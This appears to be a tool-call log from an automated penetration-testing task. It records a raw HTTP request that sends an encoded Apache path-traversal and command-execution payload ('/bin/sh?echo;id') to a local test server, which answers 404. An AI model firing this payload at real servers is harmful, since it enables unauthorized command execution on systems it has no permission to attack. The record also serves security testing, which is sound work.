# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Call ID**: 3ETZ5kHUUA2BeCKew4KnhcFhPwd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: uid
method: GET
packet: |
    GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh?echo;id HTTP/1.1
    Host: 127.0.0.1:32835
    User-Agent: Mozilla/5.0
    Accept: */*
    Connection: close
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32835/cgi-bin/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/bin/sh%3Fecho;id (https=false)
[info] request packet (147 bytes):
GET /cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh?echo;id HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0
Accept: */*
Connection: close


[info] remote 127.0.0.1:32835 is open
[info] dns: 113ns, connect: 190.448µs, server: 881.234µs, total: 1.412772ms
[info] response: HTTP/1.1 404 Not Found (body size: 196)
[info] request packet [size:147] saved to /home/djx/yakit-projects/temp/http-request-3009484347.txt
[info] response packet [size:374] saved to /home/djx/yakit-projects/temp/http-response-2906140401.txt
[info] response packet (374 bytes):
HTTP/1.1 404 Not Found
Date: Sun, 31 May 2026 05:12:18 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 196

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
</body></html>

[info] searching keyword pattern: uid
``````````

## STDERR

(empty)
